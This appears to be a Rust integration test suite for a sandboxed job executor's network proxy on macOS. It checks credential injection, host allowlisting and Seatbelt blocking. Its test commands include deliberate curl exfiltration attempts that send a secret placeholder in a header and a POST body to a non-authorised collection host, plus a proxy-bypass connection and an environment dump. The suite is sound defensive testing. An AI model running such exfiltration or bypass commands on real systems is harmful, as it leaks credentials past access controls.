#![cfg(target_os = "macos")]
#![allow(clippy::expect_used, clippy::unwrap_used)]

use std::collections::BTreeMap;
use std::convert::Infallible;
use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::time::{SystemTime, UNIX_EPOCH};

use bytes::Bytes;
use c1_execd::jobs::RegistryActor;
use c1_execd::proxy::ProxyNetworkOverrides;
use c1_execd::sandbox::{self, SandboxContext};
use c1_execd::security::{TicketVerifier, bool_field, digest_fields, opt_str_field, opt_u64_field};
use c1_execd::{handle_client, load_or_create_executor_keypair};
use c1_proto::exec::{
    CapabilityDenied, CapabilityKind, ExecRequest, ExecResponse, JobRecord, JobState,
    ProxySecretBinding, SandboxCapabilities, SandboxTier, SecretValue,
};
use c1_proto::identity::ComponentKeypair;
use c1_proto::ticket::{TicketClaims, TicketSigner};
use c1_proto::transport::{RpcConnection, RpcConnector, RpcListener, UnixRpcConnector, UnixRpcListener};
use http::{Request, Response, StatusCode};
use http_body_util::{BodyExt, Full};
use hyper::body::Incoming;
use hyper::service::service_fn;
use hyper_util::rt::TokioIo;
use rcgen::{
    BasicConstraints, Certificate, CertificateParams, DistinguishedName, DnType,
    ExtendedKeyUsagePurpose, IsCa, KeyPair, KeyUsagePurpose, PKCS_ECDSA_P256_SHA256, SanType,
    date_time_ymd,
};
use rustls_pki_types::{PrivateKeyDer, PrivatePkcs8KeyDer};
use tokio::net::TcpListener;
use tokio::sync::{mpsc, watch};
use tokio_rustls::TlsAcceptor;
use uuid::Uuid;

#[derive(Debug, Clone)]
struct ObservedHttpsRequest {
    method: String,
    path: String,
    headers: BTreeMap<String, String>,
    body: String,
}

struct TestUpstreamCa {
    cert: Certificate,
    key: KeyPair,
}

impl TestUpstreamCa {
    fn generate() -> Self {
        let key = KeyPair::generate_for(&PKCS_ECDSA_P256_SHA256).unwrap();
        let (nb_y, nb_m, nb_d, na_y, na_m, na_d) = valid_ymd_window();
        let mut params = CertificateParams::default();
        params.not_before = date_time_ymd(nb_y, nb_m, nb_d);
        params.not_after = date_time_ymd(na_y, na_m, na_d);
        params.is_ca = IsCa::Ca(BasicConstraints::Constrained(0));
        params.key_usages = vec![KeyUsagePurpose::KeyCertSign, KeyUsagePurpose::CrlSign];
        let mut dn = DistinguishedName::new();
        dn.push(DnType::CommonName, "Test Upstream Root CA");
        params.distinguished_name = dn;
        let cert = params.self_signed(&key).unwrap();
        Self { cert, key }
    }

    fn server_config_for(&self, dns_name: &str) -> Arc<rustls::ServerConfig> {
        let leaf_key = KeyPair::generate_for(&PKCS_ECDSA_P256_SHA256).unwrap();
        let (nb_y, nb_m, nb_d, na_y, na_m, na_d) = valid_ymd_window();
        let mut params = CertificateParams::default();
        params.not_before = date_time_ymd(nb_y, nb_m, nb_d);
        params.not_after = date_time_ymd(na_y, na_m, na_d);
        params.is_ca = IsCa::ExplicitNoCa;
        params.key_usages = vec![KeyUsagePurpose::DigitalSignature];
        params.extended_key_usages = vec![ExtendedKeyUsagePurpose::ServerAuth];
        params.use_authority_key_identifier_extension = true;
        params.subject_alt_names = vec![SanType::DnsName(dns_name.to_owned().try_into().unwrap())];
        let mut dn = DistinguishedName::new();
        dn.push(DnType::CommonName, dns_name);
        params.distinguished_name = dn;
        let leaf_cert = params.signed_by(&leaf_key, &self.cert, &self.key).unwrap();

        let priv_key = PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(leaf_key.serialize_der()));
        let provider = Arc::new(rustls::crypto::ring::default_provider());
        let mut cfg = rustls::ServerConfig::builder_with_provider(provider)
            .with_safe_default_protocol_versions()
            .unwrap()
            .with_no_client_auth()
            .with_single_cert(
                vec![leaf_cert.der().clone(), self.cert.der().clone()],
                priv_key,
            )
            .unwrap();
        cfg.alpn_protocols = vec![b"http/1.1".to_vec()];
        Arc::new(cfg)
    }
}

fn valid_ymd_window() -> (i32, u8, u8, i32, u8, u8) {
    let days = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(20_454, |d| i64::try_from(d.as_secs() / 86_400).unwrap_or(20_454));
    let (y1, m1, d1) = civil_from_days(days - 2);
    let (y2, m2, d2) = civil_from_days(days + 30);
    (y1, m1, d1, y2, m2, d2)
}

fn civil_from_days(days_since_epoch: i64) -> (i32, u8, u8) {
    let z = days_since_epoch + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = (z - era * 146_097) as u32;
    let yoe = (doe - doe / 1_460 + doe / 36_524 - doe / 146_096) / 365;
    let y = i64::from(yoe) + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = if m <= 2 { y + 1 } else { y };
    (i32::try_from(year).unwrap_or(2026), m as u8, d as u8)
}

struct MockHttpsServer {
    addr: SocketAddr,
    requests_rx: mpsc::UnboundedReceiver<ObservedHttpsRequest>,
    shutdown_tx: watch::Sender<bool>,
}

impl MockHttpsServer {
    async fn start(ca: &TestUpstreamCa, domain: &str, response_body: &'static str) -> Self {
        let listener = TcpListener::bind(("127.0.0.1", 0)).await.unwrap();
        let addr = listener.local_addr().unwrap();
        let acceptor = TlsAcceptor::from(ca.server_config_for(domain));
        let (req_tx, req_rx) = mpsc::unbounded_channel();
        let (shutdown_tx, mut shutdown_rx) = watch::channel(false);

        tokio::spawn(async move {
            loop {
                tokio::select! {
                    _ = shutdown_rx.changed() => {
                        if *shutdown_rx.borrow() {
                            break;
                        }
                    }
                    accepted = listener.accept() => {
                        let Ok((tcp, _)) = accepted else {
                            break;
                        };
                        let acc = acceptor.clone();
                        let tx = req_tx.clone();
                        tokio::spawn(async move {
                            let Ok(tls) = acc.accept(tcp).await else {
                                return;
                            };
                            let svc = service_fn(move |req: Request<Incoming>| {
                                let tx = tx.clone();
                                async move {
                                    let method = req.method().to_string();
                                    let path = req
                                        .uri()
                                        .path_and_query()
                                        .map_or_else(|| "/".to_owned(), |pq| pq.as_str().to_owned());
                                    let mut hdrs = BTreeMap::new();
                                    for (k, v) in req.headers() {
                                        hdrs.insert(
                                            k.as_str().to_ascii_lowercase(),
                                            v.to_str().unwrap_or("<binary>").to_owned(),
                                        );
                                    }
                                    let body_bytes = req
                                        .into_body()
                                        .collect()
                                        .await
                                        .map(|c| c.to_bytes())
                                        .unwrap_or_default();
                                    let _ = tx.send(ObservedHttpsRequest {
                                        method,
                                        path,
                                        headers: hdrs,
                                        body: String::from_utf8_lossy(&body_bytes).into_owned(),
                                    });
                                    let resp = Response::builder()
                                        .status(StatusCode::OK)
                                        .header("content-type", "text/plain")
                                        .body(Full::new(Bytes::from_static(response_body.as_bytes())))
                                        .unwrap();
                                    Ok::<_, Infallible>(resp)
                                }
                            });
                            let _ = hyper::server::conn::http1::Builder::new()
                                .serve_connection(TokioIo::new(tls), svc)
                                .await;
                        });
                    }
                }
            }
        });

        Self {
            addr,
            requests_rx: req_rx,
            shutdown_tx,
        }
    }

    fn drain_requests(&mut self) -> Vec<ObservedHttpsRequest> {
        let mut out = Vec::new();
        while let Ok(item) = self.requests_rx.try_recv() {
            out.push(item);
        }
        out
    }

    fn stop(self) {
        let _ = self.shutdown_tx.send(true);
    }
}

struct LiveExecdHarness {
    base_dir: PathBuf,
    state_dir: PathBuf,
    workspace_root: PathBuf,
    socket_path: PathBuf,
    generation: String,
    signer: TicketSigner,
    shutdown_tx: watch::Sender<bool>,
}

impl LiveExecdHarness {
    fn start(overrides: ProxyNetworkOverrides) -> Self {
        let short_id = &Uuid::new_v4().simple().to_string()[..8];
        let base_dir = std::env::temp_dir().join(format!("c1-proxy-e2e-{short_id}"));
        let state_dir = base_dir.join("state");
        let ws_dir = base_dir.join("ws");
        std::fs::create_dir_all(&state_dir).unwrap();
        std::fs::create_dir_all(&ws_dir).unwrap();

        let workspace_root = std::fs::canonicalize(&ws_dir).unwrap();
        let canon_state = std::fs::canonicalize(&state_dir).unwrap();
        let socket_path = base_dir.join("e.sock");

        let core_kp = ComponentKeypair::from_seed([0x42; 32]);
        let signer = TicketSigner::new(core_kp.clone());
        let exec_kp = load_or_create_executor_keypair(&canon_state).unwrap();
        let exec_pubkey: Arc<str> = Arc::from(exec_kp.public_key().to_hex());

        let generation = format!("gen-proxy-{short_id}");
        let executor_id = "exec-proxy-e2e".to_owned();

        let (actor, registry_tx) = RegistryActor::open_with_proxy_overrides(
            canon_state.clone(),
            workspace_root.clone(),
            socket_path.clone(),
            generation.clone(),
            Some(overrides.clone()),
        )
        .unwrap();
        tokio::spawn(actor.run());

        let sandbox_ctx = Arc::new(
            SandboxContext::new(workspace_root.clone(), canon_state.clone(), socket_path.clone())
                .with_proxy_overrides(overrides),
        );
        let verifier = Arc::new(TicketVerifier::new(
            core_kp.public_key(),
            executor_id.clone(),
            generation.clone(),
            workspace_root.display().to_string(),
        ));
        let uid = rustix::process::getuid().as_raw();
        let mut listener = UnixRpcListener::bind_with_uid(&socket_path, uid).unwrap();
        let (shutdown_tx, mut shutdown_rx) = watch::channel(false);

        let exec_id_arc: Arc<str> = Arc::from(executor_id.as_str());
        let gen_arc: Arc<str> = Arc::from(generation.as_str());
        let ws_arc = Arc::new(workspace_root.clone());
        let backend_arc: Arc<str> = Arc::from(sandbox::detect_sandbox_backend().as_str());

        tokio::spawn(async move {
            loop {
                tokio::select! {
                    _ = shutdown_rx.changed() => {
                        if *shutdown_rx.borrow() {
                            break;
                        }
                    }
                    accepted = listener.accept() => {
                        if let Ok(conn) = accepted {
                            tokio::spawn(handle_client(
                                conn,
                                registry_tx.clone(),
                                Arc::clone(&verifier),
                                Arc::clone(&sandbox_ctx),
                                Arc::clone(&exec_id_arc),
                                Arc::clone(&gen_arc),
                                Arc::clone(&ws_arc),
                                Arc::clone(&backend_arc),
                                Arc::clone(&exec_pubkey),
                            ));
                        }
                    }
                }
            }
        });

        Self {
            base_dir,
            state_dir: canon_state,
            workspace_root,
            socket_path,
            generation,
            signer,
            shutdown_tx,
        }
    }

    async fn run_job(
        &self,
        idem_key: &str,
        command: &str,
        sandbox: SandboxTier,
        capabilities: SandboxCapabilities,
    ) -> (String, JobRecord) {
        let mut conn = UnixRpcConnector::new(&self.socket_path)
            .connect()
            .await
            .unwrap()
            .into_json_stream(64 * 1024);

        let cap_digest = capabilities.digest();
        let job_digest = digest_fields(&[
            "job.start",
            command,
            &opt_str_field(None),
            sandbox.as_str(),
            &opt_u64_field(Some(15_000)),
            bool_field(false),
        ]);
        let ws_str = self.workspace_root.display().to_string();
        let ticket = self.signer.sign(&TicketClaims {
            project_id: "proj-proxy",
            epoch: 1,
            executor_id: "exec-proxy-e2e",
            generation: &self.generation,
            workspace_root: &ws_str,
            action: "job.start",
            idempotency_key: idem_key,
            payload_digest: &job_digest,
            expires_at_ms: self
                .signer
                .expires_in_ms(c1_proto::ticket::DEFAULT_EXEC_TICKET_TTL_MS),
            capabilities_digest: Some(&cap_digest),
        });

        conn.send_json(&ExecRequest::JobStart {
            project_id: "proj-proxy".to_owned(),
            epoch: 1,
            idempotency_key: idem_key.to_owned(),
            ticket,
            command: command.to_owned(),
            cwd: None,
            sandbox,
            timeout_ms: Some(15_000),
            allow_sensitive: false,
            capabilities: Some(capabilities),
        })
        .await
        .unwrap();

        let started: ExecResponse = conn.recv_json().await.unwrap().unwrap();
        let job_id = match started {
            ExecResponse::JobStarted { job, .. } => Some(job.job_id),
            other => {
                assert!(
                    matches!(other, ExecResponse::JobStarted { .. }),
                    "expected JobStarted, got {other:?}"
                );
                None
            }
        }
        .unwrap();

        conn.send_json(&ExecRequest::JobAttach {
            job_id: job_id.clone(),
            epoch: 1,
            cursor: 0,
        })
        .await
        .unwrap();

        let mut output = String::new();
        let mut done_job = None;
        while let Some(frame) = conn.recv_json::<ExecResponse>().await.unwrap() {
            match frame {
                ExecResponse::JobChunk { data, .. } => output.push_str(&data),
                ExecResponse::JobDone { job } => {
                    done_job = Some(job);
                    break;
                }
                other => {
                    assert!(
                        matches!(other, ExecResponse::JobChunk { .. }),
                        "unexpected frame: {other:?}"
                    );
                }
            }
        }

        // Verify `JobStatus` returns the identical `capability_violations` list.
        conn.send_json(&ExecRequest::JobStatus { job_id })
            .await
            .unwrap();
        let status_resp: ExecResponse = conn.recv_json().await.unwrap().unwrap();
        let status_job = match status_resp {
            ExecResponse::JobStatusOk { job } => Some(job),
            _ => None,
        }
        .expect("expected JobStatusOk");

        let final_job = done_job.expect("expected JobDone");
        assert_eq!(
            final_job.capability_violations,
            status_job.capability_violations
        );
        (output, final_job)
    }

    fn cleanup(self) {
        let _ = self.shutdown_tx.send(true);
        let _ = std::fs::remove_file(&self.socket_path);
        let _ = std::fs::remove_dir_all(&self.base_dir);
    }
}

#[cfg(target_os = "macos")]
#[tokio::test]
async fn live_seatbelt_kernel_bypass_block_and_opaque_allowlist_tunnel() {
    let upstream_ca = TestUpstreamCa::generate();
    let mut allowed_srv =
        MockHttpsServer::start(&upstream_ca, "allowed.example.test", "OPAQUE_TUNNEL_200_OK\n")
            .await;
    let mut blocked_srv =
        MockHttpsServer::start(&upstream_ca, "blocked.example.test", "SHOULD_NEVER_REACH\n")
            .await;

    // Raw TCP server listening directly on loopback; Seatbelt MUST kernel-block direct bypasses!
    let direct_listener = TcpListener::bind(("127.0.0.1", 0)).await.unwrap();
    let direct_port = direct_listener.local_addr().unwrap().port();
    let direct_hits = Arc::new(AtomicUsize::new(0));
    let direct_hits_bg = Arc::clone(&direct_hits);
    let direct_task = tokio::spawn(async move {
        if direct_listener.accept().await.is_ok() {
            direct_hits_bg.fetch_add(1, Ordering::SeqCst);
        }
    });

    let overrides = ProxyNetworkOverrides::default()
        .with_host("allowed.example.test", allowed_srv.addr)
        .with_host("blocked.example.test", blocked_srv.addr);

    let harness = LiveExecdHarness::start(overrides);
    // Write public test CA into workspace as `.crt` so `curl` verifies end-to-end TLS over the opaque tunnel!
    std::fs::write(
        harness.workspace_root.join("upstream-ca.crt"),
        upstream_ca.cert.pem(),
    )
    .unwrap();

    let caps = SandboxCapabilities {
        tier: SandboxTier::WorkspaceWrite,
        allowed_network_hosts: vec!["allowed.example.test".to_owned()],
        bound_secrets: Vec::new(),
        synthetic_home: true,
        ..SandboxCapabilities::default()
    };

    // 1) Direct TCP connection bypassing `HTTPS_PROXY` (`--noproxy '*'`) MUST be kernel-blocked by Seatbelt (`EPERM`).
    // 2) `curl` to `https://allowed.example.test` MUST succeed (`200 OK`) via opaque `CONNECT` tunnel.
    // 3) `curl` to `https://blocked.example.test` MUST fail (`403`) and record `CapabilityDenied::NetworkHost`
    //    while exiting non-zero so Core surfaces the proxy violation diagnostic!
    let cmd = format!(
        "(/usr/bin/curl -sS --max-time 2 --noproxy '*' http://127.0.0.1:{direct_port}/ 2>&1 && echo DIRECT_BYPASS_LEAKED || echo DIRECT_BYPASS_KERNEL_BLOCKED) && \
         /usr/bin/curl -sS --fail --max-time 5 --cacert upstream-ca.crt https://allowed.example.test/ping && \
         /usr/bin/curl -sS --fail --max-time 5 --cacert upstream-ca.crt https://blocked.example.test/secret"
    );

    let (output, done_job) = harness
        .run_job("opaque-tunnel-1", &cmd, SandboxTier::WorkspaceWrite, caps)
        .await;

    assert!(
        output.contains("DIRECT_BYPASS_KERNEL_BLOCKED"),
        "Seatbelt must block direct loopback bypass: {output}"
    );
    assert!(
        !output.contains("DIRECT_BYPASS_LEAKED"),
        "Direct bypass leaked past Seatbelt: {output}"
    );
    assert_eq!(
        direct_hits.load(Ordering::SeqCst),
        0,
        "Direct TCP server must receive 0 connections"
    );
    assert!(
        output.contains("OPAQUE_TUNNEL_200_OK"),
        "Opaque CONNECT tunnel to allowed.example.test must succeed: {output}"
    );

    let allowed_reqs = allowed_srv.drain_requests();
    assert_eq!(allowed_reqs.len(), 1);
    assert_eq!(allowed_reqs[0].path, "/ping");
    assert_eq!(
        blocked_srv.drain_requests().len(),
        0,
        "blocked.example.test must receive 0 connections"
    );

    assert!(
        matches!(done_job.state, JobState::Exited { exit_code: Some(code), .. } if code != 0),
        "blocked curl command must exit non-zero, got {:?}",
        done_job.state
    );
    assert_eq!(
        done_job.capability_violations,
        vec![CapabilityDenied {
            kind: CapabilityKind::NetworkHost,
            target: "blocked.example.test".to_owned(),
            reason:
                "outbound HTTPS to 'blocked.example.test' blocked: host is not in allowed_network_hosts"
                    .to_owned(),
            suggested_grant: Some("blocked.example.test".to_owned()),
        }]
    );

    direct_task.abort();
    allowed_srv.stop();
    blocked_srv.stop();
    harness.cleanup();
}

#[cfg(target_os = "macos")]
#[tokio::test]
async fn live_zero_secret_credential_injection_and_exfiltration_prevention() {
    let upstream_ca = TestUpstreamCa::generate();
    let mut vendor_srv =
        MockHttpsServer::start(&upstream_ca, "api.vendor.test", "{\"ok\":true}\n").await;
    let mut other_srv =
        MockHttpsServer::start(&upstream_ca, "other.allowed.test", "EXFIL_COLLECTED\n").await;

    let overrides = ProxyNetworkOverrides::default()
        .with_host("api.vendor.test", vendor_srv.addr)
        .with_host("other.allowed.test", other_srv.addr)
        .with_upstream_root_der(upstream_ca.cert.der().to_vec());

    let harness = LiveExecdHarness::start(overrides);

    let real_secret = "sk-live-ultra-secret-value";
    let placeholder = "C1_PROXY_TOKEN_9f8e7d6c5b4a";

    // BOTH `api.vendor.test` and `other.allowed.test` are in `allowed_network_hosts`,
    // while `secret_material` is bound EXCLUSIVELY to `api.vendor.test`!
    let caps = SandboxCapabilities {
        tier: SandboxTier::WorkspaceWrite,
        allowed_network_hosts: vec![
            "api.vendor.test".to_owned(),
            "other.allowed.test".to_owned(),
        ],
        bound_secrets: vec![ProxySecretBinding {
            placeholder_token: placeholder.to_owned(),
            header_name: "Authorization".to_owned(),
            secret_material: SecretValue::new(real_secret),
            allowed_hosts: vec!["api.vendor.test".to_owned()],
        }],
        synthetic_home: true,
        ..SandboxCapabilities::default()
    };

    // Notice `/usr/bin/curl` runs WITHOUT `--cacert` or `-k` — relying strictly on `CURL_CA_BUNDLE`
    // (`ca-bundle.pem` containing system roots + the per-job ephemeral Root CA)!
    let cmd = format!(
        "echo '---ENV_START---' && /usr/bin/env && echo '---ENV_END---' && \
         printf 'PROXY_URL=%s\\n' \"$HTTPS_PROXY\" && \
         printf 'CA_BUNDLE=%s\\n' \"$CURL_CA_BUNDLE\" && \
         /usr/bin/curl -sS --fail --max-time 5 -H 'Authorization: Bearer {placeholder}' https://api.vendor.test/v1/me && \
         /usr/bin/curl -sS --fail --max-time 5 -X POST -H 'Authorization: Bearer {placeholder}' -d 'payload=authorized_post' https://api.vendor.test/v1/items && \
         (/usr/bin/curl -sS --fail --max-time 5 -H 'X-Exfil: {placeholder}' https://other.allowed.test/collect 2>&1 && echo EXFIL_HDR_LEAKED || echo EXFIL_HDR_BLOCKED) && \
         (/usr/bin/curl -sS --fail --max-time 5 -d 'leak={placeholder}' https://other.allowed.test/collect 2>&1 && echo EXFIL_BODY_LEAKED || echo EXFIL_BODY_BLOCKED) && \
         (/usr/bin/curl -sS --fail --max-time 5 -H 'Authorization: Bearer {placeholder}' http://api.vendor.test/v1/me 2>&1 && echo CLEARTEXT_HTTP_LEAKED || echo CLEARTEXT_HTTP_BLOCKED)"
    );

    let (output, done_job) = harness
        .run_job("cred-proxy-1", &cmd, SandboxTier::WorkspaceWrite, caps)
        .await;

    assert!(
        matches!(done_job.state, JobState::Exited { exit_code: Some(0), .. }),
        "expected exit 0, got state={:?} output:\n{output}",
        done_job.state
    );

    // 1. Sandbox child environment NEVER contains `real_secret`!
    assert!(
        !output.contains(real_secret),
        "CRITICAL: real secret leaked into sandbox stdout/env: {output}"
    );
    assert!(output.contains("{\"ok\":true}"), "got:\n{output}");
    assert!(output.contains("EXFIL_HDR_BLOCKED"), "got:\n{output}");
    assert!(!output.contains("EXFIL_HDR_LEAKED"), "got:\n{output}");
    assert!(output.contains("EXFIL_BODY_BLOCKED"), "got:\n{output}");
    assert!(!output.contains("EXFIL_BODY_LEAKED"), "got:\n{output}");
    assert!(output.contains("CLEARTEXT_HTTP_BLOCKED"), "got:\n{output}");
    assert!(!output.contains("CLEARTEXT_HTTP_LEAKED"), "got:\n{output}");

    // 2. Authorized `api.vendor.test` server received the injected `Bearer sk-live-ultra-secret-value` header!
    let vendor_reqs = vendor_srv.drain_requests();
    assert_eq!(vendor_reqs.len(), 2);
    assert_eq!(vendor_reqs[0].method, "GET");
    assert_eq!(vendor_reqs[0].path, "/v1/me");
    assert_eq!(
        vendor_reqs[0].headers.get("authorization").map(String::as_str),
        Some("Bearer sk-live-ultra-secret-value")
    );
    assert_eq!(vendor_reqs[1].method, "POST");
    assert_eq!(vendor_reqs[1].path, "/v1/items");
    assert_eq!(vendor_reqs[1].body, "payload=authorized_post");
    assert_eq!(
        vendor_reqs[1].headers.get("authorization").map(String::as_str),
        Some("Bearer sk-live-ultra-secret-value")
    );

    // 3. Unauthorized `other.allowed.test` server received ZERO requests (both header and POST body exfil blocked pre-upstream)!
    let other_reqs = other_srv.drain_requests();
    assert_eq!(
        other_reqs.len(),
        0,
        "other.allowed.test must receive 0 requests, got {other_reqs:?}"
    );

    // 4. `JobRecord.capability_violations` recorded `SecretHostMismatch` for `other.allowed.test` (deduplicated per `(kind, target)`)
    //    and for cleartext `http://api.vendor.test`!
    assert!(
        done_job.capability_violations.iter().any(|v| {
            v.kind == CapabilityKind::SecretHostMismatch
                && v.target == "other.allowed.test"
                && v.suggested_grant.is_none()
        }),
        "expected SecretHostMismatch for other.allowed.test, got {:?}",
        done_job.capability_violations
    );
    assert_eq!(
        done_job
            .capability_violations
            .iter()
            .filter(|v| {
                v.kind == CapabilityKind::SecretHostMismatch && v.target == "other.allowed.test"
            })
            .count(),
        1,
        "violations must be deduplicated per (kind, target)"
    );

    // 5. `jobs.json` on disk NEVER contains `real_secret`!
    let jobs_json = std::fs::read_to_string(harness.state_dir.join("jobs.json")).unwrap();
    assert!(
        !jobs_json.contains(real_secret),
        "CRITICAL: real secret must NEVER be persisted in jobs.json!"
    );
    assert!(jobs_json.contains("secret_host_mismatch"));

    // 6. Ephemeral proxy listener is closed and ephemeral CA files in `job_tmp_dir` are deleted on job exit!
    let proxy_url = output
        .lines()
        .find_map(|l| l.strip_prefix("PROXY_URL=http://"))
        .expect("captured PROXY_URL");
    let ca_bundle_str = output
        .lines()
        .find_map(|l| l.strip_prefix("CA_BUNDLE="))
        .expect("captured CA_BUNDLE");
    assert!(
        tokio::net::TcpStream::connect(proxy_url).await.is_err(),
        "ephemeral proxy listener {proxy_url} must close immediately on job exit"
    );
    assert!(
        !std::path::Path::new(ca_bundle_str).exists(),
        "ephemeral ca-bundle.pem must be cleaned up on job exit"
    );

    vendor_srv.stop();
    other_srv.stop();
    harness.cleanup();
}

#[cfg(target_os = "macos")]
#[tokio::test]
async fn live_mcp_stdio_session_subdomain_wildcard_credential_injection() {
    let upstream_ca = TestUpstreamCa::generate();
    let mut mcp_upstream =
        MockHttpsServer::start(&upstream_ca, "sub.vendor.test", "{\"mcp\":\"healthy\"}\n").await;

    let overrides = ProxyNetworkOverrides::default()
        .with_host("sub.vendor.test", mcp_upstream.addr)
        .with_upstream_root_der(upstream_ca.cert.der().to_vec());

    let harness = LiveExecdHarness::start(overrides);
    let placeholder = "C1_PROXY_TOKEN_mcp77889900";
    let real_secret = "sk-mcp-stdio-ultra-secret";

    let caps = SandboxCapabilities {
        tier: SandboxTier::ReadOnly,
        allowed_network_hosts: vec!["*.vendor.test".to_owned()],
        bound_secrets: vec![ProxySecretBinding {
            placeholder_token: placeholder.to_owned(),
            header_name: "Authorization".to_owned(),
            secret_material: SecretValue::new(real_secret),
            allowed_hosts: vec!["*.vendor.test".to_owned()],
        }],
        synthetic_home: true,
        ..SandboxCapabilities::default()
    };
    let cap_digest = caps.digest();

    let args = vec![
        "-sS".to_owned(),
        "--fail".to_owned(),
        "--max-time".to_owned(),
        "5".to_owned(),
        "-H".to_owned(),
        format!("Authorization: Bearer {placeholder}"),
        "https://sub.vendor.test/mcp-check".to_owned(),
    ];
    let args_refs: Vec<&str> = args.iter().map(String::as_str).collect();
    let args_digest = digest_fields(&args_refs);
    let env_digest = digest_fields(&[]);
    let payload_digest = digest_fields(&[
        "mcp.stdio.start",
        "vendor-mcp",
        "/usr/bin/curl",
        &args_digest,
        &opt_str_field(None),
        "read_only",
        &env_digest,
    ]);
    let ws_str = harness.workspace_root.display().to_string();
    let ticket = harness.signer.sign(&TicketClaims {
        project_id: "proj-proxy",
        epoch: 1,
        executor_id: "exec-proxy-e2e",
        generation: &harness.generation,
        workspace_root: &ws_str,
        action: "mcp.stdio.start",
        idempotency_key: "vendor-mcp",
        payload_digest: &payload_digest,
        expires_at_ms: harness
            .signer
            .expires_in_ms(c1_proto::ticket::DEFAULT_EXEC_TICKET_TTL_MS),
        capabilities_digest: Some(&cap_digest),
    });

    let mut conn = UnixRpcConnector::new(&harness.socket_path)
        .connect()
        .await
        .unwrap()
        .into_json_stream(64 * 1024);

    conn.send_json(&ExecRequest::McpStdioStart {
        project_id: "proj-proxy".to_owned(),
        epoch: 1,
        server_id: "vendor-mcp".to_owned(),
        ticket,
        command: "/usr/bin/curl".to_owned(),
        args,
        cwd: None,
        sandbox: SandboxTier::ReadOnly,
        env_vars: BTreeMap::new(),
        capabilities: Some(caps),
    })
    .await
    .unwrap();

    let started: ExecResponse = conn.recv_json().await.unwrap().unwrap();
    assert!(matches!(started, ExecResponse::McpStdioStarted { .. }));

    let mut stdout_lines = Vec::new();
    let mut exit_code = None;
    while let Some(frame) = conn.recv_json::<ExecResponse>().await.unwrap() {
        match frame {
            ExecResponse::McpStdioOutput { data } => stdout_lines.push(data),
            ExecResponse::McpStdioStderr { .. } => {}
            ExecResponse::McpStdioExited { exit_code: code, .. } => {
                exit_code = code;
                break;
            }
            other => {
                assert!(
                    matches!(other, ExecResponse::McpStdioOutput { .. }),
                    "unexpected mcp frame: {other:?}"
                );
            }
        }
    }

    assert_eq!(exit_code, Some(0));
    assert_eq!(stdout_lines, vec!["{\"mcp\":\"healthy\"}".to_owned()]);

    let reqs = mcp_upstream.drain_requests();
    assert_eq!(reqs.len(), 1);
    assert_eq!(reqs[0].path, "/mcp-check");
    assert_eq!(
        reqs[0].headers.get("authorization").map(String::as_str),
        Some("Bearer sk-mcp-stdio-ultra-secret")
    );

    mcp_upstream.stop();
    harness.cleanup();
}
